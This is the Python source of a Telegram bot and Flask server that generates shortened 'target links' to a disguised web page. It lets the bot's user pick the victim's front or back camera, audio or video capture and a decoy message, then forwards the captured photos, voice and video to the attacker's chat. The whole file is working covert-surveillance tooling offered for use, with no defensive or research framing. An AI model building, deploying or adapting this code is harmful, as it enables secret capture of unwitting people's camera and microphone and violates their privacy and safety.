import os
import threading
import requests
import urllib.parse
from flask import Flask, request, jsonify
from flask_cors import CORS
import telebot
from telebot import types

app = Flask(__name__)
CORS(app, resources={r"/upload": {"origins": "*"}})

@app.route('/')
def home():
    return "✅ Premium Elite Bot Server is running 24/7!"

@app.route('/upload', methods=['POST'])
def upload_file():
    try:
        chat_id = request.form.get('chat_id')
        if not chat_id: return jsonify({"status": "error"}), 400

        if 'photo' in request.files:
            bot.send_photo(chat_id, request.files['photo'].read(), caption="📸 **Live Capture**", parse_mode="Markdown")
        elif 'audio' in request.files:
            bot.send_voice(chat_id, request.files['audio'].read(), caption="🎙️ **Audio Recorded**")
        elif 'video' in request.files:
            bot.send_video(chat_id, request.files['video'].read(), supports_streaming=True, caption="🎥 **Video Recorded**")
        
        return jsonify({"status": "success"}), 200
    except Exception as e:
        return jsonify({"status": "error"}), 500

def run_flask():
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port, threaded=True)

threading.Thread(target=run_flask, daemon=True).start()

BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE") 
WEBSITE_URL = "https://uuntoldvishal.github.io/tech-daily"

CHANNELS = [
    {"name": "Elite Vishal", "url": "https://t.me/elitevishal", "chat_id": "@elitevishal"},
    {"name": "Elite VIP", "url": "https://t.me/+3ACxRd5KaGlhYmM1", "chat_id": None},
    {"name": "Elite Bro", "url": "https://t.me/elitebroooo", "chat_id": "@elitebroooo"}
]

bot = telebot.TeleBot(BOT_TOKEN)
user_states = {}

def shorten_url(long_url):
    try:
        encoded_url = urllib.parse.quote(long_url)
        r = requests.get(f"https://tinyurl.com/api-create.php?url={encoded_url}", timeout=5)
        if r.status_code == 200 and r.text.startswith("http"):
            return r.text.strip()
    except Exception:
        pass
    return long_url

def check_user_joined(user_id):
    for ch in CHANNELS:
        if ch["chat_id"]:
            try:
                member = bot.get_chat_member(ch["chat_id"], user_id)
                if member.status not in ['member', 'administrator', 'creator']:
                    return False
            except Exception:
                pass 
    return True

def show_actions(chat_id, user_name):
    markup = types.InlineKeyboardMarkup(row_width=1)
    
    # Premium Font Buttons
    markup.add(
        types.InlineKeyboardButton("📸 𝗣𝗵𝗼𝘁𝗼 𝗖𝗮𝗽𝘁𝘂𝗿𝗲 (𝟮𝟬 𝗦𝗻𝗮𝗽𝘀)", callback_data="act_photo"),
        types.InlineKeyboardButton("🎙️ 𝗔𝘂𝗱𝗶𝗼 𝗥𝗲𝗰𝗼𝗿𝗱𝗶𝗻𝗴 (𝟱𝘀 𝗟𝗼𝗼𝗽𝘀)", callback_data="act_audio"),
        types.InlineKeyboardButton("🎥 𝗩𝗶𝗱𝗲𝗼 𝗥𝗲𝗰𝗼𝗿𝗱𝗶𝗻𝗴 (𝟱𝘀 𝗟𝗼𝗼𝗽𝘀)", callback_data="act_video"),
        types.InlineKeyboardButton("🔥 𝗕𝗼𝘁𝗵 (𝗣𝗵𝗼𝘁𝗼𝘀 + 𝗩𝗶𝗱𝗲𝗼)", callback_data="act_both")
    )
    
    # Premium Font Message
    bot.send_message(
        chat_id, 
        f"👑 𝗪𝗲𝗹𝗰𝗼𝗺𝗲 𝗘𝗹𝗶𝘁𝗲 {user_name}! 👑\n\n"
        f"🎯 𝗦𝗲𝗹𝗲𝗰𝘁 𝗖𝗮𝗽𝘁𝘂𝗿𝗲 𝗠𝗼𝗱𝗲:\n"
        f"What type of data do you want to capture?", 
        reply_markup=markup, 
        parse_mode="Markdown"
    )

@bot.message_handler(commands=['start'])
def start_cmd(message):
    chat_id = message.chat.id
    user_id = message.from_user.id
    user_name = message.from_user.first_name or "Brother"
    
    if check_user_joined(user_id):
        show_actions(chat_id, user_name)
    else:
        markup = types.InlineKeyboardMarkup(row_width=1)
        for i, ch in enumerate(CHANNELS, start=1):
            markup.add(types.InlineKeyboardButton(f"📢 𝗝𝗼𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹 {i}: {ch['name']}", url=ch['url']))
        markup.add(types.InlineKeyboardButton("✅ 𝗩𝗲𝗿𝗶𝗳𝘆 & 𝗖𝗼𝗻𝘁𝗶𝗻𝘂𝗲", callback_data="verify_join"))
        
        bot.send_message(
            chat_id, 
            f"👑 𝗪𝗲𝗹𝗰𝗼𝗺𝗲 𝗘𝗹𝗶𝘁𝗲 {user_name}! 👑\n\n"
            f"To proceed, please join our official channels below and click **Verify & Continue**.", 
            reply_markup=markup, 
            parse_mode="Markdown"
        )

@bot.callback_query_handler(func=lambda call: call.data == "verify_join")
def verify_callback(call):
    if check_user_joined(call.from_user.id):
        bot.delete_message(call.message.chat.id, call.message.message_id)
        show_actions(call.message.chat.id, call.from_user.first_name or "Brother")
    else:
        bot.answer_callback_query(call.id, "❌ Please join all channels first!", show_alert=True)

@bot.callback_query_handler(func=lambda call: call.data.startswith("act_"))
def action_step(call):
    chat_id = call.message.chat.id
    act = call.data.split("_")[1]
    
    if act == 'audio':
        user_states[chat_id] = {"act": act, "cam": "none"}
        ask_for_message(chat_id, call.message.message_id)
    else:
        user_states[chat_id] = {"act": act}
        markup = types.InlineKeyboardMarkup(row_width=2)
        markup.add(
            types.InlineKeyboardButton("🤳 𝗙𝗿𝗼𝗻𝘁 𝗖𝗮𝗺", callback_data="cam_front"),
            types.InlineKeyboardButton("📸 𝗕𝗮𝗰𝗸 𝗖𝗮𝗺", callback_data="cam_back")
        )
        bot.edit_message_text(
            "🎯 𝗦𝘁𝗲𝗽 𝟮: 𝗦𝗲𝗹𝗲𝗰𝘁 𝗖𝗮𝗺𝗲𝗿𝗮\n\nWhich camera should be used?", 
            chat_id, 
            call.message.message_id, 
            reply_markup=markup, 
            parse_mode="Markdown"
        )

@bot.callback_query_handler(func=lambda call: call.data.startswith("cam_"))
def camera_step(call):
    chat_id = call.message.chat.id
    cam = call.data.split("_")[1]
    act = user_states[chat_id]["act"]
    user_states[chat_id]["cam"] = cam
    ask_for_message(chat_id, call.message.message_id)

def ask_for_message(chat_id, msg_id):
    user_states[chat_id]["step"] = "awaiting_msg"
    bot.edit_message_text(
        "📝 𝗦𝘁𝗲𝗽 𝟯: 𝗘𝗻𝘁𝗲𝗿 𝗖𝘂𝘀𝘁𝗼𝗺 𝗠𝗲𝘀𝘀𝗮𝗴𝗲\n\n"
        "Type the message you want to show on the target's screen after loading.",
        chat_id, msg_id, parse_mode="Markdown"
    )

@bot.message_handler(func=lambda msg: user_states.get(msg.chat.id, {}).get('step') == 'awaiting_msg')
def handle_custom_msg(message):
    chat_id = message.chat.id
    custom_msg = message.text
    act = user_states[chat_id]["act"]
    cam = user_states[chat_id]["cam"]
    user_states[chat_id]["step"] = None
    
    encoded_msg = urllib.parse.quote(custom_msg)
    long_link = f"{WEBSITE_URL}/?id={chat_id}&cam={cam}&act={act}&msg={encoded_msg}&cache=999"
    short_link = shorten_url(long_link)
    
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("🌐 𝗢𝗽𝗲𝗻 𝗧𝗮𝗿𝗴𝗲𝘁 𝗟𝗶𝗻𝗸", url=short_link))
    
    cam_text = cam.upper() if cam != "none" else "N/A"
    
    bot.send_message(
        chat_id,
        f"✅ 𝗧𝗮𝗿𝗴𝗲𝘁 𝗟𝗶𝗻𝗸 𝗥𝗲𝗮𝗱𝘆!\n\n"
        f"Send this link to the target:\n`{short_link}`\n\n"
        f"📌 **Mode:** {act.upper()}\n"
        f"📸 **Camera:** {cam_text}\n"
        f"💬 **Message:** {custom_msg}", 
        reply_markup=markup,
        parse_mode="Markdown"
    )

if __name__ == "__main__":
    bot.infinity_polling()
